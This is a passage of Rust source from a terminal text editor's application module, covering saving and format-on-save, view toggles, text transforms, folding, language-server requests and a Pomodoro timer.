        if self
            .editor
            .active_tab()
            .and_then(|t| t.path.as_ref())
            .is_none()
        {
            self.run_action("file.save_as");
            return;
        }
        // T572: a file this user can't write offers Save As up front rather
        // than failing at the write.
        if self
            .editor
            .active_tab()
            .is_some_and(|t| t.fs_access == crate::editor::FsAccess::ReadOnly)
        {
            self.status = t!("status.file_not_writable").to_string();
            self.run_action("file.save_as");
            return;
        }
        if !self.write_active_to_disk() {
            return;
        }
        // T626: saving the settings file applies it live; T627: so does
        // saving the project settings file.
        if self
            .active_path()
            .is_some_and(|p| self.is_settings_file(&p) || self.is_project_settings_file(&p))
        {
            self.reload_settings_from_disk();
        }
        // Format on save: re-format via the language server, then re-save once the
        // edits land (see `apply_lsp_edits`). The plain save above already wrote
        // the file, so it is never lost if formatting is slow or unsupported.
        // Both read the buffer's language settings (T627).
        let (format_on_save, tab_width) = {
            let s = self.buffer_settings();
            (s.save.format_on_save, s.tab_width)
        };
        // A notebook is saved exactly as written (T804): a formatter would
        // re-indent its JSON and turn every line into a diff.
        if self
            .active_path()
            .is_some_and(|p| notebook::is_notebook_path(&p))
        {
            return;
        }
        if format_on_save && self.prettier_format_on_save() {
            return;
        }
        if format_on_save
            && let Some(p) = self.active_path()
            && self.lsp.handles(&p)
        {
            self.format_save_pending = Some(p.clone());
            // Sync first, so the request carries the version that was just
            // saved and its reply isn't judged stale against it (T652).
            self.lsp_sync_active();
            let tab_size = u32::try_from(tab_width).unwrap_or(4);
            self.lsp.request_formatting(&p, tab_size);
        }
    }

    /// `file.save_all` (T654): save every dirty, file-backed tab.
    ///
    /// Untitled and scratch buffers (no path), the editable search-results
    /// buffer and directory listing, images, read-only tabs and files this user can't write are
    /// skipped and counted, since none can be saved in place. Saving stops
    /// at the first failure, leaving that tab active so the error is next
    /// to its cause; otherwise the original tab is re-activated. Format on
    /// save is not run: it is a per-file language-server round trip that
    /// [`App::save`] owns for the active buffer.
    fn save_all(&mut self) {
        let original = self.editor.active;
        let (targets, skipped) = self.savable_dirty_tabs();
        let mut saved = 0usize;
        for i in targets {
            self.editor.active = i;
            if !self.write_active_to_disk() {
                let path = self.editor.active_tab().map_or_default(Tab::display_path);
                self.status = t!("status.save_all_stopped", count = saved, path = path).to_string();
                return;
            }
            saved = saved.plus(1);
        }
        self.editor.active = original;
        self.status = if skipped == 0 {
            t!("status.saved_all", count = saved).to_string()
        } else {
            t!("status.saved_all_skipped", count = saved, skipped = skipped).to_string()
        };
    }

    /// The dirty tabs Save All (and focus-lost auto-save, T628) can write in
    /// place, by index, and how many dirty tabs it has to skip: untitled
    /// buffers, images, remote and read-only tabs, and files this user can't
    /// write.
    fn savable_dirty_tabs(&self) -> (Vec<usize>, usize) {
        let wgrep = Path::new(Self::WGREP_RESULTS_PATH);
        let dir_edit = Path::new(Self::DIR_EDIT_PATH);
        let mut targets = Vec::new();
        let mut skipped = 0usize;
        for (i, t) in self.editor.tabs.iter().enumerate().filter(|(_, t)| t.dirty) {
            // A Cowork guest's shared-in tab is saved by its host (Save asks).
            let savable = t
                .path
                .as_deref()
                .is_some_and(|p| p != wgrep && p != dir_edit)
                && !t.is_image()
                && !t.is_remote()
                && !t.read_only
                && t.fs_access != crate::editor::FsAccess::ReadOnly;
            if savable {
                targets.push(i);
            } else {
                skipped = skipped.plus(1);
            }
        }
        (targets, skipped)
    }

    /// Write the active buffer to its file (applying the on-save options) and
    /// notify the language server. Returns whether the write succeeded. Does *not*
    /// trigger format-on-save — used both by [`App::save`] and the format-on-save
    /// re-save so the latter can't recurse.
    fn write_active_to_disk(&mut self) -> bool {
        self.write_active_to_disk_with(false)
    }

    /// [`App::write_active_to_disk`]; `overwrite` skips the save-conflict
    /// check (the user chose to overwrite, T713). A conflict opens the
    /// overwrite / compare / cancel question; a lost remote connection
    /// refuses the save and keeps the buffer as it is.
    fn write_active_to_disk_with(&mut self, overwrite: bool) -> bool {
        if self.remote_save_blocked() {
            return false;
        }
        let opts = self.save_options();
        // Captured before the attempt (T539, Run H): it doesn't change on
        // failure, and `save_active`'s `Err` case is a bare `io::Error` with
        // no path attached, so this is the only chance to name it.
        let path_before = self.editor.active_tab().and_then(|t| t.path.clone());
        // T857: a file an agent proposed is checked again here, just before
        // the write, so a link swapped in since the agent asked is refused.
        if self.acp_save_refused() {
            return false;
        }
        // T832: and written through the contained writer, so a link swapped
        // in between that check and the write is refused too.
        let within = path_before
            .as_ref()
            .and_then(|p| self.acp_written.get(p))
            .cloned();
        let saved = if let Some(root) = within {
            self.editor.save_active_within(opts, &root, overwrite)
        } else if overwrite {
            self.editor.save_active_overwriting(opts)
        } else {
            self.editor.save_active(opts)
        };
        match saved {
            Ok(p) => {
                self.status = t!("status.saved", path = p.display()).to_string();
                if self.lsp.handles(&p) {
                    // The save may have trimmed the buffer: the server hears
                    // of the change before the save (T966).
                    self.lsp_sync_active();
                    let text = self.editor.active_tab().map_or_default(Tab::text);
                    self.lsp.did_save(&p, &text);
                }
                self.code_lens_saved(&p);
                self.doc_extras_saved(&p);
                // Persist the undo tree and a Local History snapshot alongside
                // the saved content (T720).
                if let Some(saved_text) = self.editor.active_tab().map(|tab| {
                    let text = tab.text();
                    if self.settings.editor_behavior.persistent_undo {
                        crate::undo_store::save(&p, &text, tab.editor.code_ref().history());
                    }
                    text
                }) {
                    self.take_local_history_snapshot(&p, &saved_text);
                }
                // Anchored IM threads that moved with the text (T753).
                self.im_threads_saved(&p);
                // The text is on disk: its hot-exit backup is obsolete (T629).
                self.drop_active_backup(None);
                // Off the UI thread, coalesced with the rest of a Save All (T800a).
                self.request_git_refresh();
                true
            }
            Err(e) => {
                if crate::authority::WriteConflict::is(&e)
                    && let Some(p) = path_before
                {
                    self.open_save_conflict(p);
                    return false;
                }
                self.note_remote_error(&e);
                let unmappable = e
                    .get_ref()
                    .and_then(|inner| inner.downcast_ref::<crate::encoding::Unmappable>());
                let msg = match (unmappable, &path_before) {
                    (Some(u), Some(p)) => t!(
                        "msg.save_unmappable",
                        path = p.display(),
                        encoding = u.encoding,
                        ch = u.ch,
                        code = format!("{:04X}", u32::from(u.ch))
                    )
                    .to_string(),
                    _ => path_before.map_or_else(
                        || t!("msg.save_failed", error = e).to_string(),
                        |p| t!("msg.save_failed_path", path = p.display(), error = e).to_string(),
                    ),
                };
                self.messages.error(msg);
                false
            }
        }
    }

    /// On-save normalization options derived from the active buffer's
    /// settings (its language's overrides included, T627).
    fn save_options(&self) -> crate::editor::SaveOptions {
        let settings = self.buffer_settings();
        let mut opts = crate::editor::SaveOptions {
            trim_trailing_whitespace: settings.save.trim_trailing_whitespace,
            ensure_final_newline: settings.save.ensure_final_newline,
        };
        // Let the active file's .editorconfig override the global on-save rules.
        if self.settings.typing.editorconfig
            && let Some(path) = self.editor.active_tab().and_then(|t| t.path.as_deref())
        {
            let ec = crate::editorconfig::resolve(path);
            if let Some(v) = ec.trim_trailing_whitespace {
                opts.trim_trailing_whitespace = v;
            }
            if let Some(v) = ec.insert_final_newline {
                opts.ensure_final_newline = v;
            }
        }
        // And the file's own modelines win over its .editorconfig.
        if let Some(v) = self.active_modeline().insert_final_newline {
            opts.ensure_final_newline = v;
        }
        // A notebook is saved exactly as written (T804).
        if self
            .editor
            .active_tab()
            .and_then(|t| t.path.as_deref())
            .is_some_and(notebook::is_notebook_path)
        {
            opts.trim_trailing_whitespace = false;
            opts.ensure_final_newline = false;
        }
        opts
    }

    // ----- view toggles ---------------------------------------------------

    /// Toggle the left dock (the file explorer). Revealing it also reveals the
    /// active file in the tree.
    fn toggle_left_dock(&mut self) {
        self.visible.toggle(Visible::EXPLORER);
        self.settings.panels.show_explorer = self.visible.contains(Visible::EXPLORER);
        if self.visible.contains(Visible::EXPLORER)
            && let Some(p) = self.editor.active_tab().and_then(|t| t.path.clone())
        {
            self.explorer.reveal(&p);
        }
    }

    /// Toggle the right dock (the message drawer).
    fn toggle_right_dock(&mut self) {
        self.visible.toggle(Visible::MESSAGES);
        self.settings.panels.show_messages = self.visible.contains(Visible::MESSAGES);
    }

    /// Toggle the bottom status bar, persisting the choice.
    fn toggle_status_bar(&mut self) {
        self.visible.toggle(Visible::STATUS_BAR);
        self.settings.secondary_panels.show_status_bar = self.visible.contains(Visible::STATUS_BAR);
    }

    /// Toggle zen (focus) mode: hide the explorer, messages, bottom dock, and
    /// status bar for distraction-free editing, restoring them on the next toggle.
    /// The change is runtime-only — it does not overwrite the saved settings.
    fn toggle_zen(&mut self) {
        if let Some((explorer, messages, bottom, status)) = self.zen_saved.take() {
            self.visible.set(Visible::EXPLORER, explorer);
            self.visible.set(Visible::MESSAGES, messages);
            self.visible.set(Visible::BOTTOM_DOCK, bottom);
            self.visible.set(Visible::STATUS_BAR, status);
        } else {
            self.zen_saved = Some((
                self.visible.contains(Visible::EXPLORER),
                self.visible.contains(Visible::MESSAGES),
                self.visible.contains(Visible::BOTTOM_DOCK),
                self.visible.contains(Visible::STATUS_BAR),
            ));
            self.visible.set(Visible::EXPLORER, false);
            self.visible.set(Visible::MESSAGES, false);
            self.visible.set(Visible::BOTTOM_DOCK, false);
            self.visible.set(Visible::STATUS_BAR, false);
        }
    }

    /// Whether zen (focus) mode is active.
    #[must_use]
    pub fn is_zen(&self) -> bool {
        self.zen_saved.is_some()
    }

    /// The sticky-scroll header line: the source line of the enclosing scope whose
    /// own header has scrolled off the top of the viewport. `None` when sticky
    /// scroll is off, the top is visible, or there is no enclosing scope.
    #[must_use]
    pub fn sticky_header(&self) -> Option<String> {
        if !self.settings.editor_behavior.sticky_scroll {
            return None;
        }
        let tab = self.editor.active_tab()?;
        if tab.is_image() {
            return None;
        }
        let top = self.editor.top_visible_line(); // 0-based first visible line
        if top == 0 {
            return None;
        }
        // The enclosing symbol is the last one declared strictly above the
        // first visible line (0-based `top`), so its own header is scrolled off.
        self.enclosing_symbol(top.checked_sub(1)?, &self.sticky_scan)
            .map(|s| s.text)
    }

    /// The breadcrumb for the active buffer: its file name, then the enclosing
    /// symbol at the cursor (`file ▸ symbol`). Empty when there is no buffer.
    #[must_use]
    pub fn breadcrumb(&self) -> String {
        let Some(tab) = self.editor.active_tab() else {
            return String::new();
        };
        let name = tab.path.as_ref().and_then(|p| p.file_name()).map_or_else(
            || t!("ui.untitled").to_string(),
            |n| n.to_string_lossy().into_owned(),
        );
        if tab.is_image() {
            return name;
        }
        let line = self.editor.cursor_1based().0;
        let symbol = line
            .checked_sub(1)
            .and_then(|at| self.enclosing_symbol(at, &self.crumb_scan));
        match symbol {
            Some(sym) => format!("{name}  \u{25b8}  {}", sym.name),
            None => name,
        }
    }

    /// The last declaration at or above 0-based line `at` of the active
    /// tab's buffer (T858), read up from that line rather than out of the
    /// whole buffer; `memo` is the caller's own record of what it saw
    /// ([`App::sticky_scan`] or [`App::crumb_scan`]). `None` when there is
    /// no active tab or no declaration above.
    fn enclosing_symbol(
        &self,
        at: usize,
        memo: &std::cell::RefCell<Option<enclosing_symbol::SymbolScan>>,
    ) -> Option<crate::palette::Symbol> {
        let tab = self.editor.active_tab()?;
        enclosing_symbol::enclosing_symbol(
            tab.editor.code_ref(),
            self.editor.active,
            tab.path.as_ref(),
            at,
            &mut memo.borrow_mut(),
        )
    }

    /// Toggle the bottom dock (log/output/data panel), persisting the choice.
    fn toggle_bottom_dock(&mut self) {
        self.visible.toggle(Visible::BOTTOM_DOCK);
        self.settings.panels.show_bottom_dock = self.visible.contains(Visible::BOTTOM_DOCK);
        if !self.visible.contains(Visible::BOTTOM_DOCK) && self.focus == Focus::BottomDock {
            self.focus = Focus::Editor;
        }
    }

    /// Toggle the editor's right-side scroll bar, persisting the choice.
    fn toggle_scrollbar(&mut self) {
        self.visible.toggle(Visible::SCROLLBAR);
        self.settings.viewport.show_scrollbar = self.visible.contains(Visible::SCROLLBAR);
        self.status = if self.visible.contains(Visible::SCROLLBAR) {
            t!("status.scrollbar_on")
        } else {
            t!("status.scrollbar_off")
        }
        .to_string();
    }

    /// Toggle whether the menu bar shows hover tooltips (help text) for its menus
    /// and items. Persisted via `settings.viewport.show_menu_tooltips`.
    fn toggle_menu_tooltips(&mut self) {
        self.settings.viewport.show_menu_tooltips = !self.settings.viewport.show_menu_tooltips;
        self.status = t!(
            "status.menu_tooltips",
            on = self.settings.viewport.show_menu_tooltips
        )
        .to_string();
    }

    /// Apply a case transform to the current selection, re-selecting the result.
    /// No-op (with a status) when there is no selection or the tab is an image.
    fn change_case(&mut self, f: fn(&str) -> String) {
        let Some(t) = self.editor.active_tab_mut() else {
            self.status = t!("status.no_selection").into();
            return;
        };
        let found = (!t.is_image())
            .then(|| t.editor.selection_span())
            .flatten()
            .and_then(|(s, e)| (s != e).then(|| (s, e, t.editor.char_text(s, e))));
        let Some((s, e, text)) = found else {
            self.status = t!("status.no_selection").into();
            return;
        };
        let new = f(&text);
        let new_len = new.chars().count();
        replace_char_span(t, (s, e), &new);
        t.editor
            .set_selection(Some(Selection::new(s, s.plus(new_len))));
        t.dirty = true;
        t.preview = false;
    }

    /// Apply a text transform to the selection, or to the whole buffer when
    /// nothing is selected, replacing it with the result. Used by the Convert and
    /// Checksum tools. No-op (with a status) on an image tab or empty input.
    fn transform_selection_or_buffer(&mut self, f: impl Fn(&str) -> String) {
        self.transform_selection_or_buffer_try(|input| Ok::<_, String>(f(input)));
    }

    /// Like [`Self::transform_selection_or_buffer`] but for fallible transforms
    /// (Convert tools that parse their input). On `Err` the buffer is left
    /// untouched and the error is shown in the status line. No-op (with a status)
    /// on an image tab or empty input.
    fn transform_selection_or_buffer_try<E: std::fmt::Display>(
        &mut self,
        f: impl Fn(&str) -> Result<String, E>,
    ) {
        if self.active_read_only() {
            self.status = t!("status.read_only_blocked").into();
            return;
        }
        let Some(tab) = self.editor.active_tab_mut() else {
            return;
        };
        if tab.is_image() {
            self.status = t!("status.no_selection").into();
            return;
        }
        let target = match tab.editor.get_selection() {
            Some(sel) if !sel.is_empty() => Some((sel.start, sel.end)),
            _ => None,
        };
        let input = match target {
            Some((s, e)) => tab.editor.get_content_slice(s, e),
            None => tab.editor.get_content(),
        };
        if input.is_empty() {
            self.status = t!("status.no_selection").into();
            return;
        }
        let output = match f(&input) {
            Ok(out) => out,
            Err(e) => {
                self.status = t!("status.convert_failed", error = e.to_string()).to_string();
                return;
            }
        };
        let output_len = output.chars().count();
        // Place the caret at the end of the replacement so it stays in range
        // even when the new text is shorter than the old (set_content leaves
        // the old cursor untouched, which would otherwise point past the end).
        let (new, caret) = match target {
            None => (output, output_len),
            Some((start, end)) => {
                let chars: Vec<char> = tab.editor.get_content().chars().collect();
                let n = chars.len();
                let start = start.min(n);
                let end = end.min(n).max(start);
                let mut out: String = chars.get(..start).unwrap_or(&[]).iter().collect();
                out.push_str(&output);
                out.extend(chars.get(end..).unwrap_or(&[]));
                (out, start.plus(output_len))
            }
        };
        tab.editor.set_content(&new);
        tab.editor.set_selection(None);
        tab.editor.set_cursor(caret);
        tab.dirty = true;
        tab.preview = false;
    }

    /// Open a fresh throwaway scratch buffer (unsaved, with a header line).
    fn new_scratch_buffer(&mut self) {
        self.editor
            .new_tab_with_content(&format!("{}\n\n", t!("scratch.header")));
        self.focus = Focus::Editor;
        self.status = t!("status.scratch").into();
    }

    /// Rewrite the active buffer with a pure cursor-relative transform
    /// (`(text, cursor) -> Option<(new text, new cursor)>`; see
    /// [`crate::textops`]). On a miss, shows the `miss` status key when given.
    /// Read-only buffers are gated upstream by `run_edit_action`.
    fn rewrite_at_cursor(
        &mut self,
        f: impl Fn(&str, usize) -> Option<(String, usize)>,
        miss: Option<&str>,
    ) {
        let Some(tab) = self.editor.active_tab_mut() else {
            return;
        };
        if tab.is_image() {
            return;
        }
        let cursor = tab.editor.get_cursor();
        let text = tab.editor.get_content();
        if let Some((new, pos)) = f(&text, cursor) {
            tab.editor.set_content(&new);
            tab.editor.set_cursor(pos);
            tab.dirty = true;
        } else if let Some(key) = miss {
            self.status = t!(key).to_string();
        }
    }

    /// Increment (or decrement) the integer at/after the cursor by `delta`,
    /// leaving the cursor on the number.
    fn bump_number(&mut self, delta: i64) {
        self.rewrite_at_cursor(
            |text, cursor| crate::textops::bump_number_at(text, cursor, delta),
            Some("status.no_number"),
        );
    }

    /// Transpose text around the cursor with `f` (chars or words), updating the
    /// buffer and cursor. No-op when `f` finds nothing to swap.
    fn transpose(&mut self, f: fn(&str, usize) -> Option<(String, usize)>) {
        self.rewrite_at_cursor(f, None);
    }

    /// Delete the text unit at the cursor with `f` (character, word, sentence,
    /// paragraph or section), updating the buffer and cursor. No-op when `f`
    /// finds no such unit.
    fn delete_unit(&mut self, f: fn(&str, usize) -> Option<(String, usize)>) {
        self.rewrite_at_cursor(f, None);
    }

    /// Hard-wrap (fill) text at the `wrap_column` setting (or the file's
    /// modeline): the selection when
    /// there is one, otherwise the paragraph around the cursor (the run of
    /// non-blank lines holding it). No-op (with a status note) when the text is
    /// already wrapped or the cursor is not in a paragraph.
    fn wrap_text(&mut self) {
        // A modeline's `tw`/`fill-column` wins over the setting.
        let width = self
            .active_modeline()
            .wrap_column
            .unwrap_or_else(|| self.buffer_settings().wrap_column);
        let selected = self
            .editor
            .active_tab_mut()
            .and_then(|t| t.editor.get_selection())
            .is_some_and(|sel| !sel.is_empty());
        if selected {
            self.transform_selection_or_buffer(|text| crate::textops::wrap(text, width));
        } else {
            self.rewrite_at_cursor(
                |text, cursor| crate::textops::wrap_paragraph_at(text, cursor, width),
                Some("status.no_wrap"),
            );
        }
    }

    /// Toggle the boolean-ish token under the cursor to its opposite (true/false,
    /// yes/no, `&&`/`||`, …). No-op (with a status note) when nothing matches.
    fn smart_toggle(&mut self) {
        self.rewrite_at_cursor(crate::textops::smart_toggle_at, Some("status.no_toggle"));
    }

    // ----- Org structure / dates / links (Emacs Org-menu parity) ----------

    // ----- Org-roam --------------------------------------------------------

    /// Accept the calendar's selected date: open its daily note (dailies mode) or
    /// insert the formatted date at the cursor. Closes the calendar.
    fn calendar_accept(&mut self) {
        self.visible.set(Visible::CALENDAR, false);
        let dailies = self.flags.contains(AppFlags::CALENDAR_DAILIES);
        self.flags.remove(AppFlags::CALENDAR_DAILIES);
        if dailies {
            let date = self.calendar.selected_formatted("%Y-%m-%d");
            self.roam_open_daily(&date);
        } else {
            let text = self
                .calendar
                .selected_formatted(Self::locale_date_pattern());
            let area = self.editor_view();
            self.editor.insert_str(&text, area);
        }
    }

    /// Today's date as a `(year, month, day)` tuple in the local zone, for
    /// Org column-view `CLOCKSUM_T`/age calculations.
    fn today_ymd() -> (i32, u32, u32) {
        let now = jiff::ZonedDateTime::now();
        (
            i32::from(now.year()),
            u32::from(now.month().unsigned_abs()),
            u32::from(now.day().unsigned_abs()),
        )
    }

    // ----- Org-node --------------------------------------------------------

    /// Surround the selection with a bracket/quote pair for an `edit.surround.*`
    /// action (add on first use, remove on repeat — `toggle_wrap` handles both).
    /// Returns `true` if `action` was a known surround pair.
    fn surround(&mut self, action: &str) -> bool {
        let (open, close) = match action {
            "edit.surround.paren" => ("(", ")"),
            "edit.surround.bracket" => ("[", "]"),
            "edit.surround.brace" => ("{", "}"),
            "edit.surround.angle" => ("<", ">"),
            "edit.surround.double_quote" => ("\"", "\""),
            "edit.surround.single_quote" => ("'", "'"),
            "edit.surround.backtick" => ("`", "`"),
            _ => return false,
        };
        self.toggle_wrap(open, close);
        true
    }

    /// Toggle `prefix`/`suffix` around the active selection (a conventional wrap;
    /// see [`crate::affix::toggle`]). With no selection, insert the empty pair and
    /// leave the cursor between the two halves. With several carets, every
    /// caret's selection is toggled (T943; see [`Self::toggle_wrap_every_caret`]).
    fn toggle_wrap(&mut self, prefix: &str, suffix: &str) {
        if self.toggle_wrap_every_caret(prefix, suffix) {
            return;
        }
        let area = self.layout.editor;
        let selection = self
            .editor
            .active_tab_mut()
            .and_then(|t| t.editor.get_selection_text());
        match selection {
            Some(sel) if !sel.is_empty() => {
                let wrapped = crate::affix::toggle(&sel, prefix, suffix);
                self.editor.insert_str(&wrapped, area);
            }
            _ => {
                self.editor.insert_str(&format!("{prefix}{suffix}"), area);
                if let Some(t) = self.editor.active_tab_mut() {
                    let cursor = t.editor.get_cursor();
                    t.editor.set_cursor(cursor.minus(suffix.chars().count()));
                }
            }
        }
    }

    /// [`Self::toggle_wrap`] at every caret when there are several (T943):
    /// each caret's selection is wrapped or unwrapped on its own, and a bare
    /// caret gets the empty pair with the caret between the halves, all as
    /// one undo step. [`Editor::edit_selections`] applies the edits in
    /// buffer order with a running offset, so a later caret (on the same line
    /// or a later one) moves by the affixes inserted before it. A wrapped
    /// selection leaves a bare caret after its text, as one selection does.
    /// Returns `false` when there is one caret (or no tab), leaving the job
    /// to the single-selection path; a read-only or image tab is left alone.
    ///
    /// [`Editor::edit_selections`]: crate::editor_core::editor::Editor::edit_selections
    fn toggle_wrap_every_caret(&mut self, prefix: &str, suffix: &str) -> bool {
        use crate::editor_core::multicursor::SelectionEdit;
        let area = self.layout.editor;
        let Some(t) = self.editor.active_tab_mut() else {
            return false;
        };
        if !t.editor.has_multi_carets() {
            return false;
        }
        if t.is_image() || t.read_only {
            return true;
        }
        let inside = prefix.chars().count();
        let pair = format!("{prefix}{suffix}");
        let edits: Vec<SelectionEdit> = t
            .editor
            .caret_anchors()
            .into_iter()
            .map(|(anchor, cursor)| {
                let (start, end) = (anchor.min(cursor), anchor.max(cursor));
                if start == end {
                    SelectionEdit::new(start, end, &pair).selecting(inside, inside)
                } else {
                    let selected = t.editor.get_content_slice(start, end);
                    SelectionEdit::new(start, end, &crate::affix::toggle(&selected, prefix, suffix))
                }
            })
            .collect();
        t.editor.edit_selections(&edits);
        t.editor.focus(&area);
        t.dirty = true;
        t.preview = false;
        true
    }

    // ----- Color Converter ------------------------------------------------

    // ----- Unit Converter -------------------------------------------------

    // ----- Calculator -----------------------------------------------------

    // ----- Regex tester ---------------------------------------------------

    /// Whether the active tab's path has a (case-insensitive) `.org`
    /// extension. Shared gate for every Org-only, non-`org.*`-prefixed
    /// context check (drawer folding, table editing).
    fn active_is_org(&self) -> bool {
        self.active_path()
            .and_then(|p| {
                p.extension()
                    .and_then(|e| e.to_str())
                    .map(str::to_ascii_lowercase)
            })
            .as_deref()
            == Some("org")
    }

    // ----- Org table editor (crates/vix-org-table) -------------------------
    //
    // Context-sensitive Tab/RET/Meta-arrow/Shift-arrow handling lives in
    // `org_table_key`, gated on the cursor being inside a pipe table so it
    // never affects any other keybinding. The `org.table.*` actions below
    // (menu items, `C-c`-chord bindings) follow the same
    // `(text, cursor) -> Option<new state>` adapter shape as
    // `org_rewrite_line`/`org_move_subtree`, reporting
    // `status.org_table_no_table` on a miss.

    /// Toggle the fold at the cursor line; reports "nothing to fold" when no foldable range
    /// starts there.
    fn toggle_fold_at_cursor(&mut self) {
        if let Some(t) = self.editor.active_tab_mut() {
            let line = {
                let code = t.editor.code_ref();
                code.char_to_line(t.editor.get_cursor())
            };
            if t.editor.toggle_fold(line) {
                return;
            }
        }
        self.status = t!("status.no_fold").to_string();
    }

    /// `editor.fold` / `editor.unfold`: fold (or unfold) the innermost range
    /// around the cursor line, never toggling (T658).
    fn fold_at_cursor(&mut self, fold: bool) {
        if let Some(t) = self.editor.active_tab_mut() {
            let line = t.editor.code_ref().char_to_line(t.editor.get_cursor());
            let changed = if fold {
                t.editor.fold(line)
            } else {
                t.editor.unfold(line)
            };
            if changed {
                return;
            }
        }
        self.status = t!("status.no_fold").to_string();
    }

    // ----- Inlay hints ----------------------------------------------------

    // ----- Document highlight ---------------------------------------------

    /// Request the occurrences of the symbol under the cursor to highlight (LSP).
    fn request_document_highlight(&mut self) {
        if let Some(path) = self.active_path()
            && self.lsp.handles(&path)
        {
            let (line, character) = self.cursor_lsp_position(&path);
            self.lsp.request_document_highlight(&path, line, character);
        } else {
            self.status = t!("status.lsp_inactive").to_string();
        }
    }

    // ----- Selection range (expand / shrink) ------------------------------

    /// Request selection ranges at the cursor; `expand` chooses the direction the
    /// response is applied in.
    fn request_selection_range(&mut self, expand: bool) {
        let Some(path) = self.active_path() else {
            self.status = t!("status.lsp_inactive").to_string();
            return;
        };
        // With a language server, use its selection-range chain (expand + shrink).
        if self.lsp.handles(&path) {
            let (line, character) = self.cursor_lsp_position(&path);
            self.expand_selection_dir = Some(expand);
            self.lsp.request_selection_range(&path, line, character);
            return;
        }
        // Offline fallback: expand to the enclosing Tree-sitter node; shrink
        // undoes the last offline expansion (T616).
        if expand {
            self.expand_selection_to_node();
        } else {
            self.shrink_selection_offline();
        }
    }

    /// Jump the cursor to the HTML/XML tag matching the one under the cursor.
    fn goto_matching_tag(&mut self) {
        let Some(t) = self.editor.active_tab() else {
            return;
        };
        let cursor = t.editor.get_cursor();
        // Read the rope out from the cursor, not a copy of the buffer (T851).
        let rope = t.editor.code_ref().rope();
        let back = |at: usize| {
            let mut chars = rope.chars_at(at);
            std::iter::from_fn(move || chars.prev())
        };
        match crate::tags::matching_tag_in(rope.len_chars(), cursor, |at| rope.chars_at(at), back) {
            Some(off) => {
                let area = self.editor_view();
                self.editor.goto_offset(off, area);
            }
            None => self.status = t!("status.no_matching_tag").to_string(),
        }
    }

    /// Grow the active selection to the smallest enclosing Tree-sitter node
    /// (offline structural selection), remembering the old one for the
    /// offline shrink. No-op without a parse tree.
    fn expand_selection_to_node(&mut self) {
        let Some(t) = self.editor.active_tab_mut() else {
            return;
        };
        let (s, e) = {
            let cursor = t.editor.get_cursor();
            t.editor.get_selection().map_or((cursor, cursor), |sel| {
                (sel.start.min(sel.end), sel.start.max(sel.end))
            })
        };
        match t.editor.code_ref().expand_to_node(s, e) {
            Some((ns, ne)) => self.select_remembering(ns, ne),
            None => self.status = t!("status.no_node_selection").to_string(),
        }
    }

    // ----- Code actions ---------------------------------------------------

    /// Request code actions for the selection (or cursor line), passing the
    /// overlapping diagnostics in the request context.
    fn request_code_action(&mut self) {
        let Some(t) = self.editor.active_tab_mut() else {
            self.status = t!("status.lsp_inactive").to_string();
            return;
        };
        let Some(path) = t.path.clone() else {
            self.status = t!("status.lsp_inactive").to_string();
            return;
        };
        if !self.lsp.handles(&path) {
            self.status = t!("status.lsp_inactive").to_string();
            return;
        }
        let enc = self.lsp.encoding_for(&path);
        // Range: the selection if any, else the whole cursor line.
        let (start, end) = {
            let sel = t.editor.get_selection().filter(|s| !s.is_empty());
            let code = t.editor.code_ref();
            if let Some(s) = sel {
                (
                    char_to_lsp_pos(code, s.start.min(s.end), enc),
                    char_to_lsp_pos(code, s.start.max(s.end), enc),
                )
            } else {
                let cur = t.editor.get_cursor();
                let line = code.char_to_line(cur);
                let line_start = code.line_to_char(line);
                let line_end = line_start.plus(code.line_len(line));
                (
                    char_to_lsp_pos(code, line_start, enc),
                    char_to_lsp_pos(code, line_end, enc),
                )
            }
        };
        // The servers' own diagnostic objects overlapping the range (a server
        // matches them against its own, T902); rebuilt from the parsed ones
        // only when none were kept as sent.
        let mut diags = self.lsp.diagnostic_context(&path, start.0, end.0);
        if diags.is_empty() {
            diags = self.rebuilt_diagnostic_context(&path, start.0, end.0);
        }
        let only = self.code_action_intent.only();
        self.lsp.request_code_action_only(
            &path,
            start,
            end,
            &serde_json::Value::Array(diags),
            only,
        );
    }

    /// Minimal diagnostic objects for the lines `first..=last` of `path`,
    /// rebuilt from the parsed diagnostics (range, severity, message).
    fn rebuilt_diagnostic_context(
        &self,
        path: &Path,
        first: u32,
        last: u32,
    ) -> Vec<serde_json::Value> {
        self.lsp
            .diagnostics_for(path)
            .iter()
            .filter(|d| d.range.start.line <= last && d.range.end.line >= first)
            .map(|d| {
                serde_json::json!({
                    "range": {
                        "start": { "line": d.range.start.line, "character": d.range.start.character },
                        "end": { "line": d.range.end.line, "character": d.range.end.character }
                    },
                    "severity": severity_number(d.severity),
                    "message": d.message,
                })
            })
            .collect()
    }

    /// Handle a key for the code-action chooser: Up/Down move, Enter applies,
    /// Esc closes.
    fn code_action_key(&mut self, key: KeyEvent) {
        match key.code {
            KeyCode::Esc => self.code_actions = None,
            KeyCode::Up => {
                if let Some(m) = self.code_actions.as_mut() {
                    m.selected = m.selected.minus(1);
                }
            }
            KeyCode::Down => {
                if let Some(m) = self.code_actions.as_mut() {
                    m.selected = m.selected.plus(1).min(m.actions.len().minus(1));
                }
            }
            KeyCode::Enter => self.apply_selected_code_action(),
            KeyCode::Char('p') => self.preview_selected_code_action(),
            _ => {}
        }
    }

    /// Apply the highlighted code action's workspace edit and close the chooser.
    fn apply_selected_code_action(&mut self) {
        let Some(menu) = self.code_actions.take() else {
            return;
        };
        if let Some((title, edit)) = menu.actions.into_iter().nth(menu.selected) {
            if edit.is_empty() {
                self.status = t!("status.code_action_no_edit", title = title).to_string();
            } else {
                self.apply_workspace_edit(&edit);
            }
        }
    }

    // ----- Pomodoro -------------------------------------------------------

    /// Open the Pomodoro dialog. Reveals an already-running timer if there is
    /// one; otherwise starts a fresh idle timer at the default 25 minutes.
    pub(super) fn open_pomodoro(&mut self) {
        if self.pomodoro.is_none() {
            self.pomodoro = Some(crate::pomodoro_tool::Timer::new());
            self.pomodoro_last_tick = None;
        }
        self.visible.set(Visible::POMODORO, true);
    }

    /// Run the dialog's primary button: Start while idle (which closes the dialog
    /// and lets the countdown run in the background), or Stop/Cancel while
    /// running (which resets to idle and keeps the dialog open).
    fn pomodoro_primary(&mut self) {
        use crate::pomodoro_tool::Phase;
        let Some(t) = self.pomodoro.as_mut() else {
            return;
        };
        if t.phase == Phase::Idle {
            t.start();
            self.pomodoro_last_tick = Some(std::time::Instant::now());
            self.visible.set(Visible::POMODORO, false); // run in the background
        } else {
            t.stop();
        }
    }

    /// Whether a Pomodoro countdown is currently running (so the event loop
    /// ticks faster to keep the display current).
    #[must_use]
